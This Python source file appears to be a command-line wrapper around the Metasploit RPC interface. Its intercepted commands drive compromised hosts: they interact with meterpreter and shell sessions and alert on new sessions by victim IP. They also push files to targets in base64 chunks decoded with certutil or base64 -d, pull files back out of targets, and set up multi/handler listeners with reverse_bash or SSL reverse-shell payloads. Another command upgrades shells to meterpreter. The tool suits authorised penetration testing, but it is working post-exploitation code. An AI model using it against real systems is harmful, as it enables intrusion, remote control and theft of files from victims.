import time
import sys
import re
import base64
import os
import argparse
import threading
import select

from pymetasploit3.msfrpc import MsfRpcClient

try:
    import readline
except ImportError:
    import pyreadline3 as readline
    
try:
    import termios
    import tty
    import pty
    IS_WINDOWS = False
except ImportError:
    import msvcrt
    IS_WINDOWS = True

# Regex to extract the standard msfconsole prompt
PROMPT_REGEX = re.compile(r'(msf\d*(?:\s+[^>]+)?\s*>\s*)$')

# ===================================================
# Background Session Watcher Thread
# ===================================================
def session_watcher(client, console, state):
    """
    Monitors session count in the background and displays an interrupt notification
    containing source IP info and unread output when a new session is established.
    """
    try:
        last_sessions = set(client.sessions.list.keys())
    except Exception:
        last_sessions = set()

    while True:
        try:
            current_sessions_dict = client.sessions.list
            current_sessions = set(current_sessions_dict.keys())
            
            # Extract newly added session IDs
            new_sessions = current_sessions - last_sessions

            if new_sessions:
                # Save currently typed prompt and buffer
                current_buffer = readline.get_line_buffer()
                
                # Clear the current line on screen
                sys.stdout.write("\r" + " " * (len(state["prompt"]) + len(current_buffer) + 5) + "\r")

                # Iterate over new sessions and print alerts with source IP information
                for s_id in new_sessions:
                    s_info = current_sessions_dict.get(s_id, {})
                    
                    # Extract source IP/port from session info (with fallback handling)
                    peer_host = s_info.get('tunnel_peer', '').split(':')[0] if s_info.get('tunnel_peer') else None
                    if not peer_host:
                        peer_host = s_info.get('peer_host') or s_info.get('session_host') or 'Unknown IP'
                    
                    peer_port = s_info.get('session_port') or s_info.get('peer_port') or ''
                    port_str = f":{peer_port}" if peer_port else ""

                    s_type = s_info.get('type', 'shell')

                    sys.stdout.write(f"[!] Alert: New {s_type} session {s_id} established from {peer_host}{port_str}! (Total: {len(current_sessions)})\n")

                # Force flush pending system messages from Metasploit console
                time.sleep(0.5)
                msf_extra_output = ""
                for _ in range(3):
                    res = console.read()
                    data = res.get('data', '')
                    if data:
                        msf_extra_output += data
                    if not res.get('busy', False) and not data:
                        break
                    time.sleep(0.1)
                
                if msf_extra_output:
                    sys.stdout.write(msf_extra_output.rstrip() + "\n")
                
                # Restore saved prompt and buffer
                sys.stdout.write(f"{state['prompt']}{current_buffer}")
                sys.stdout.flush()
                
                last_sessions = current_sessions
            elif len(current_sessions) < len(last_sessions):
                # Update session set if a session gets disconnected
                last_sessions = current_sessions

        except Exception:
            pass
        time.sleep(2)


def read_console_output(console, state, max_no_data=8, sleep_interval=0.05):
    """
    Synchronizes output for the Metasploit msfconsole.
    """
    full_buffer = ""
    no_data_count = 0
    time.sleep(0.1)
    
    while True:
        res = console.read()
        data = res.get('data', '')
        is_busy = res.get('busy', False)
        
        if data:
            full_buffer += data
            no_data_count = 0
            sys.stdout.write(data)
            sys.stdout.flush()
        else:
            no_data_count += 1

        match = PROMPT_REGEX.search(full_buffer)
        if match and not is_busy:
            break
            
        if is_busy:
            no_data_count = 0
            time.sleep(sleep_interval)
            continue
            
        if no_data_count >= max_no_data:
            break
            
        time.sleep(sleep_interval)

    if not full_buffer:
        return

    match = PROMPT_REGEX.search(full_buffer)
    if match:
        state["prompt"] = match.group(1)


def interact_with_meterpreter_session(client, session_id):
    """
    Meterpreter セッションとの対話ループ
    """
    try:
        current_session = client.sessions.session(session_id)
    except Exception as e:
        print(f"[-] Failed to access session {session_id}: {e}")
        return

    print(f"[*] Interacting with Meterpreter Session {session_id}...")
    print("[*] Type 'background' or 'exit' to return to msfconsole.")

    while True:
        try:
            cmd = input(f"meterpreter ({session_id}) > ").strip()
            
            if not cmd:
                continue

            # セッション脱出・終了コマンドのローカル処理
            if cmd in ['background', 'bg']:
                print(f"[*] Backgrounding session {session_id}...")
                break

            if cmd in ['exit', 'quit']:
                print(f"[*] Terminating session {session_id}...")
                # サーバー側へ exit を通知して破棄を試みる
                try:
                    current_session.write("exit\n")
                except Exception:
                    pass
                break

            # 通常コマンドの送信
            output = current_session.run_with_output(cmd)
            if output:
                print(output, end="")

        except KeyError:
            # exit 実行時やセッション断絶時に発生する KeyError を無視して安全に抜ける
            print(f"\n[*] Session {session_id} closed.")
            break
        except KeyboardInterrupt:
            print(f"\n[*] Backgrounding session {session_id}...")
            break
        except Exception as e:
            print(f"\n[-] Session error: {e}")
            break


def interact_with_shell_session(client, session_id):
    """
    Leverages the target's returned prompt as-is and eliminates manual prompt rendering
    to prevent double prompt display ($ $).
    """

    print(f"\n[*] Interacting with Session {session_id} (Shell)...")
    print("[*] Press Ctrl+C or type 'background' to return to msfconsole.\n")
    
    # Read and clear buffered initial data immediately after connecting (contains the initial prompt)
    res = client.call('session.shell_read', [session_id])
    if res and res.get('data'):
        sys.stdout.write(res['data'])
        sys.stdout.flush()

    # ===================================================
    # Define single-character input function (read character without echo)
    # ===================================================
    if IS_WINDOWS:
        def get_char():
            return msvcrt.getch().decode('utf-8', errors='ignore')
    else:
        import termios
        import tty
        def get_char():
            fd = sys.stdin.fileno()
            old_settings = termios.tcgetattr(fd)
            try:
                tty.setraw(fd)
                ch = sys.stdin.read(1)
            finally:
                termios.tcsetattr(fd, termios.TCSADRAIN, old_settings)
            return ch

    # ===================================================
    # Main Interaction Loop
    # ===================================================
    while True:
        try:
            cmd_buffer = ""
            escape_state = 0 # State flag to detect escape sequences such as arrow keys

            while True:
                ch = get_char()
                
                # Exit on Ctrl+C (ASCII code 3)
                if ord(ch) == 3:
                    raise KeyboardInterrupt

                # Confirm command on Enter key (CR / LF) and proceed to send
                if ch in ('\r', '\n'):
                    sys.stdout.write('\n')
                    sys.stdout.flush()
                    break

                # Backspace handling (Linux: 127 or 8)
                if ord(ch) in (127, 8):
                    if len(cmd_buffer) > 0:
                        cmd_buffer = cmd_buffer[:-1]
                        # Delete sequence to erase 1 character on screen
                        sys.stdout.write('\b \b')
                        sys.stdout.flush()
                    continue

                # ---------------------------------------------------
                # Control character filtering (Arrow keys, etc.)
                # ---------------------------------------------------
                if ord(ch) == 27:  # ESC (\x1b)
                    escape_state = 1
                    continue
                elif escape_state == 1:
                    if ch == '[':
                        escape_state = 2
                    else:
                        escape_state = 0
                    continue
                elif escape_state == 2:
                    # Ignore arrow keys (A, B, C, D)
                    escape_state = 0
                    continue

                # Echo printable characters back to screen and append to buffer
                if ord(ch) >= 32:  # Printable characters only
                    sys.stdout.write(ch)
                    sys.stdout.flush()
                    cmd_buffer += ch

            # Session handling
            if cmd_buffer.strip() == 'background':
                print(f"[*] Session {session_id} backgrounded.")
                break
            if cmd_buffer.strip() == 'exit':
                client.call('session.shell_write', [session_id, "exit\n"])
                print(f"[*] Session {session_id} closed.")
                break

            # Send command to target
            client.call('session.shell_write', [session_id, cmd_buffer + "\n"])
            
            # Wait for and display response from target (includes the next prompt)
            time.sleep(0.1)
            for _ in range(8):
                res = client.call('session.shell_read', [session_id])
                if res and res.get('data'):
                    output = res['data']
                    # Remove command echo-back if sent by target to prevent duplicate display
                    if output.startswith(cmd_buffer):
                        output = output[len(cmd_buffer):].lstrip('\r\n')
                    
                    sys.stdout.write(output)
                    sys.stdout.flush()
                else:
                    break
                time.sleep(0.05)

        except (KeyboardInterrupt, EOFError):
            print(f"\n[*] Backgrounding Session {session_id}...")
            break

def interactive_msfconsole(host, username, password, port):
    print(f"[*] Connecting to Metasploit RPC at {host}:{port} as {username}...")
    try:
        # Explicitly set all keyword arguments (Recommended)
        client = MsfRpcClient(password=password, username=username, server=host, port=port, ssl=True)
    except Exception as e:
        print(f"[-] Connection failed: {e}")
        return

    console = client.consoles.console()
    console_id = console.grid if hasattr(console, 'grid') else console.cid

    print("[*] Creating module cache for auto-completion...")
    cached_modules = []
    try:
        for m_type in ['exploits', 'auxiliary', 'post', 'payloads', 'encoders', 'nops']:
            modules = getattr(client.modules, m_type)
            prefix = m_type[:-1] if m_type != 'auxiliary' else 'auxiliary'
            cached_modules.extend([f"{prefix}/{m}" for m in modules])
        print(f"[+] Cached {len(cached_modules)} modules successfully.")
    except Exception as e:
        print(f"[-] Failed to create cache: {e}")

    state = {"prompt": "msf6 > "}

    # ---------------------------------------------------
    # Launch monitoring thread with console object passed
    # ---------------------------------------------------
    watcher = threading.Thread(target=session_watcher, args=(client, console, state), daemon=True)
    watcher.start()

    read_console_output(console, state)

    def completer(text, state_num):
        buffer = readline.get_line_buffer()
        if buffer.startswith("use "):
            search_str = buffer[4:]
            matches = [m for m in cached_modules if m.startswith(search_str)]
            if state_num < len(matches):
                return "use " + matches[state_num]
            return None
        else:
            if state_num == 0:
                try:
                    res = client.call('console.tabs', [str(console_id), buffer])
                    tabs = res.get('tabs', [])
                    valid_matches = []
                    for t in tabs:
                        valid_matches.append(t)
                    completer.current_matches = valid_matches
                except Exception:
                    completer.current_matches = []
            if state_num < len(completer.current_matches):
                return completer.current_matches[state_num]
            return None

    completer.current_matches = []
    readline.parse_and_bind("tab: complete")
    readline.set_completer(completer)
    readline.set_completer_delims('\t\n`@$><=;|&(')

    try:
        while True:
            try:
                cmd = input(state["prompt"])
                
                if not cmd.strip():
                    console.write("\n")
                    read_console_output(console, state)
                    continue

                if cmd.strip().lower() in ['exit', 'quit']:
                    print("[*] Exiting.")
                    break

                parts = cmd.strip().split()
                if not parts:
                    continue
                
                command_name = parts[0].lower()

                # ===================================================
                # Intercept: sessions -i [ID]
                # ===================================================
                if command_name == 'sessions' and len(parts) > 2 and parts[1] == '-i':
                    session_id = str(parts[2])
                    sessions_list = client.sessions.list
                    s_info = sessions_list.get(session_id) or sessions_list.get(int(session_id) if session_id.isdigit() else -1)
                    
                    if not s_info:
                        print(f"[-] Session {session_id} does not exist.")
                        continue

                    s_type = s_info.get('type', '').lower()
                    if s_type == 'meterpreter':
                        interact_with_meterpreter_session(client, session_id)
                    else:
                        interact_with_shell_session(client, session_id)
                    
                    console.write("\n")
                    read_console_output(console, state)
                    continue

                # ===================================================
                # Intercept: upload [SESSION] [LOCAL] [REMOTE]
                # ===================================================
                elif command_name == "upload":
                    if len(parts) < 4:
                        print("Usage: upload <session> <local> <remote> [win/linux]")
                        continue

                    session_id = parts[1]
                    local_path = parts[2]
                    remote_path = parts[3]
                    user_os = parts[4].lower() if len(parts) > 4 else None

                    if not os.path.exists(local_path):
                        print(f"[-] Local file not found: {local_path}")
                        continue

                    sessions_list = client.sessions.list
                    s_info = sessions_list.get(session_id) or sessions_list.get(int(session_id) if session_id.isdigit() else -1)
                    if not s_info:
                        print(f"[-] Session {session_id} not active or not found.")
                        continue

                    s_type = s_info.get('type', '').lower()
                    platform = s_info.get('platform', '').lower()

                    if s_type == 'meterpreter':
                        print(f"[*] Uploading via Meterpreter API...")
                        try:
                            current_session = client.sessions.session(session_id)
                            output = current_session.run_with_output(f"upload \"{local_path}\" \"{remote_path}\"")
                            if output: print(output)
                        except Exception as e:
                            print(f"[-] Meterpreter upload failed: {e}")
                    else:
                        print(f"[*] Starting Base64 chunk transfer to Shell session...")
                        with open(local_path, "rb") as f:
                            b64_data = base64.b64encode(f.read()).decode('utf-8')

                        is_windows = True if (user_os == 'win' or 'windows' in platform) else False
                        
                        if is_windows:
                            tmp_file = r"%TEMP%\tmp.b64"
                            echo_cmd = f"echo {{chunk}} >> {tmp_file}\n"
                            decode_cmd = f"certutil -decode {tmp_file} \"{remote_path}\"\n"
                            clean_cmd = f"del {tmp_file}\n"
                            client.call('session.shell_write', [session_id, f"del {tmp_file} 2>nul\n"])
                        else:
                            tmp_file = "/tmp/tmp.b64"
                            echo_cmd = f"echo -n '{{chunk}}' >> {tmp_file}\n"
                            decode_cmd = f"base64 -d {tmp_file} > \"{remote_path}\"\n"
                            clean_cmd = f"rm -f {tmp_file}\n"
                            client.call('session.shell_write', [session_id, f"rm -f {tmp_file}\n"])

                        time.sleep(0.5)
                        chunk_size = 1000
                        chunks = [b64_data[i:i+chunk_size] for i in range(0, len(b64_data), chunk_size)]
                        total_chunks = len(chunks)

                        print(f"[*] Sending {total_chunks} blocks...")
                        for idx, chunk in enumerate(chunks, 1):
                            client.call('session.shell_write', [session_id, echo_cmd.format(chunk=chunk)])
                            sys.stdout.write(f"\r[+] Progress: {idx}/{total_chunks} blocks")
                            sys.stdout.flush()
                            time.sleep(0.04)
                            client.call('session.shell_read', [session_id])
                        
                        print("\n[*] Decoding and cleaning up on target...")
                        client.call('session.shell_write', [session_id, decode_cmd])
                        time.sleep(1.0)
                        client.call('session.shell_write', [session_id, clean_cmd])
                        time.sleep(0.5)
                        client.call('session.shell_read', [session_id])
                        print(f"[+] Upload process completed. Target path: {remote_path}")
                    
                    console.write("\n")
                    read_console_output(console, state)
                    continue

                # ===================================================
                # Intercept: download [SESSION] [REMOTE] [LOCAL]
                # ===================================================
                elif command_name == "download":
                    if len(parts) < 4:
                        print("Usage: download <session> <local> <remote> [win/linux]")
                        continue

                    session_id = parts[1]
                    remote_path = parts[2]
                    local_path = parts[3]
                    user_os = parts[4].lower() if len(parts) > 4 else None

                    sessions_list = client.sessions.list
                    s_info = sessions_list.get(session_id) or sessions_list.get(int(session_id) if session_id.isdigit() else -1)
                    if not s_info:
                        print(f"[-] Session {session_id} does not exist.")
                        continue

                    session_type = s_info.get('type', '').lower()
                    platform = s_info.get('platform', '').lower()

                    if session_type == 'meterpreter':
                        print(f"[*] Downloading from Session {session_id} (Meterpreter)...")
                        try:
                            current_session = client.sessions.session(session_id)
                            output = current_session.run_with_output(f"download \"{remote_path}\" \"{local_path}\"")
                            if output:
                                print(output, end="")
                        except Exception as e:
                            print(f"[-] Download failed: {e}")
                        
                        console.write("\n")
                        read_console_output(console, state)
                        continue

                    else:
                        print(f"[*] Starting transfer from Session {session_id} (Shell)...")
                        
                        is_windows = False
                        if user_os == 'win' or 'windows' in platform:
                            is_windows = True
                        
                        # Clear left-over buffer
                        client.call('session.shell_read', [session_id])
                        time.sleep(0.3)

                        print("[*] Executing encoding process on target...")
                        if is_windows:
                            cmd_str = f"powershell -Command \"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{remote_path}'))\"\n"
                        else:
                            cmd_str = f"base64 -w 0 \"{remote_path}\" 2>/dev/null || base64 \"{remote_path}\"\n"
                        
                        client.call('session.shell_write', [session_id, cmd_str])

                        print("[*] Reading data from target...", end="")
                        sys.stdout.flush()
                        
                        raw_data = ""
                        no_data_count = 0
                        # Read continuously until no data arrives (timeout method)
                        while True:
                            res = client.call('session.shell_read', [session_id])
                            if res and res.get('data'):
                                raw_data += res['data']
                                no_data_count = 0
                                sys.stdout.write(".")
                                sys.stdout.flush()
                            else:
                                no_data_count += 1
                            
                            if no_data_count >= 12:  # Stop if no data for ~1.2 seconds
                                break
                            time.sleep(0.1)

                        print("\n[*] Parsing data lines...")

                        # Break data into lines
                        lines = raw_data.splitlines()
                        clean_lines = []

                        for line in lines:
                            l_strip = line.strip()
                            if not l_strip:
                                continue
                            # Exclude the 1st line containing the command execution (echo back)
                            if "base64" in l_strip or "powershell" in l_strip:
                                continue
                            clean_lines.append(l_strip)

                        # Remove the very last line containing prompt/noise shadow
                        if len(clean_lines) > 1:
                            print("[*] Removing the last line (prompt/noise shadow)...")
                            clean_lines.pop()

                        # Combine and filter out non-Base64 characters
                        pure_b64 = "".join(clean_lines)
                        b64_payload = re.sub(r'[^A-Za-z0-9+/=]', '', pure_b64)

                        if not b64_payload:
                            print("[-] No valid Base64 data could be extracted.")
                            continue

                        try:
                            decoded_bytes = base64.b64decode(b64_payload)
                            with open(local_path, "wb") as f:
                                f.write(decoded_bytes)
                            print(f"[+] Download complete: {local_path} ({len(decoded_bytes)} bytes)")
                        except Exception as e:
                            print(f"[-] Failed to decode or write file: {e}")

                        # Sync back smoothly to the msf console
                        console.write("\n")
                        read_console_output(console, state)
                        continue

                # ===================================================
                # Intercept: handle [PORT] [ssl]
                # ===================================================
                elif command_name == 'handle':
                    if len(parts) < 2:
                        print("Usage: handle <port> [ssl]")
                        continue
                    lport = parts[1]
                    is_ssl = len(parts) > 2 and parts[2].lower() == 'ssl'
                    
                    console.write("use exploit/multi/handler\n")
                    if is_ssl:
                        console.write("set PAYLOAD cmd/unix/python/shell_reverse_tcp_ssl\n")
                        console.write("set HandlerSSLCert server.pem\n")
                    else:
                        console.write("set PAYLOAD cmd/unix/reverse_bash\n")
                    
                    console.write("set ExitOnSession false\n")
                    console.write("set AutoVerifySession false\n")
                    console.write("set LHOST 0.0.0.0\n")
                    console.write(f"set LPORT {lport}\n")
                    read_console_output(console, state)
                    continue

                # ===================================================
                # Intercept: s -u [SESSION_ID] [LPORT] [OPTIONAL: LHOST]
                # ===================================================
                elif command_name == 's' and len(parts) > 1 and parts[1] == '-u':
                    # Validate required arguments (s -u <ID> <PORT>)
                    if len(parts) < 4:
                        print("[-] Usage: s -u <SESSION_ID> <LPORT> [LHOST]")
                        print("[-] Example: s -u 1 4445")
                        print("[-] Example: s -u 1 4445 192.168.1.10")
                        continue

                    session_id = parts[2]
                    lport = parts[3]
                    lhost = parts[4] if len(parts) > 4 else None

                    print(f"[*] Upgrading Session {session_id} to Meterpreter on port {lport}...")

                    # Send commands to MSFRPC console
                    console.write("use post/multi/manage/shell_to_meterpreter\n")
                    console.write(f"set SESSION {session_id}\n")
                    console.write(f"set LPORT {lport}\n")
                    if lhost:
                        console.write(f"set LHOST {lhost}\n")
                    
                    # Execute module
                    console.write("run\n")

                    # Wait and flush console output
                    time.sleep(1.0)
                    read_console_output(console, state)

                    # Return to main context
                    time.sleep(0.5)
                    console.write("back\n")
                    read_console_output(console, state)
                    
                    state["prompt"] = "msf6 > "
                    continue

                # ===================================================
                # Standard Commands
                # ===================================================
                else:
                    console.write(cmd + "\n")
                    read_console_output(console, state)

                    # Detect 'use' command and update prompt accordingly
                    if command_name == 'use' and len(parts) > 1:
                        module_path = parts[1].strip()
                        # Extract type and short name (e.g., exploit/multi/handler -> multi/handler), or display as-is
                        # Format to match standard msfconsole display: msf6 exploit(multi/handler) >
                        if '/' in module_path:
                            m_type, m_name = module_path.split('/', 1)
                            state["prompt"] = f"msf6 {m_type}({m_name}) > "
                        else:
                            state["prompt"] = f"msf6 ({module_path}) > "

                    # Reset prompt back to default on 'back' command
                    elif command_name == 'back':
                        state["prompt"] = "msf6 > "

            except KeyboardInterrupt:
                print("\n[*] Execution interrupted (Ctrl+C)")
                try:
                    console.write("\x03")
                    read_console_output(console, state)
                except Exception:
                    pass
                continue
            except EOFError:
                print("\n[*] Exiting.")
                break
    finally:
        print("[*] Closing console...")
        try:
            console.destroy()
        except Exception:
            pass


import argparse

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description="Metasploit RPC Interactive Console Wrapper")
    parser.add_argument('-U', '--username', default='msf', help="Metasploit RPC username (default: msf)")
    parser.add_argument('-P', '--password', required=True, help="Metasploit RPC password")
    parser.add_argument('-a', '--address', default='127.0.0.1', help="Metasploit RPC server IP address")
    parser.add_argument('-p', '--port', type=int, default=8443, help="Metasploit RPC server port")
    
    args = parser.parse_args()
    interactive_msfconsole(host=args.address, username=args.username, password=args.password, port=args.port)
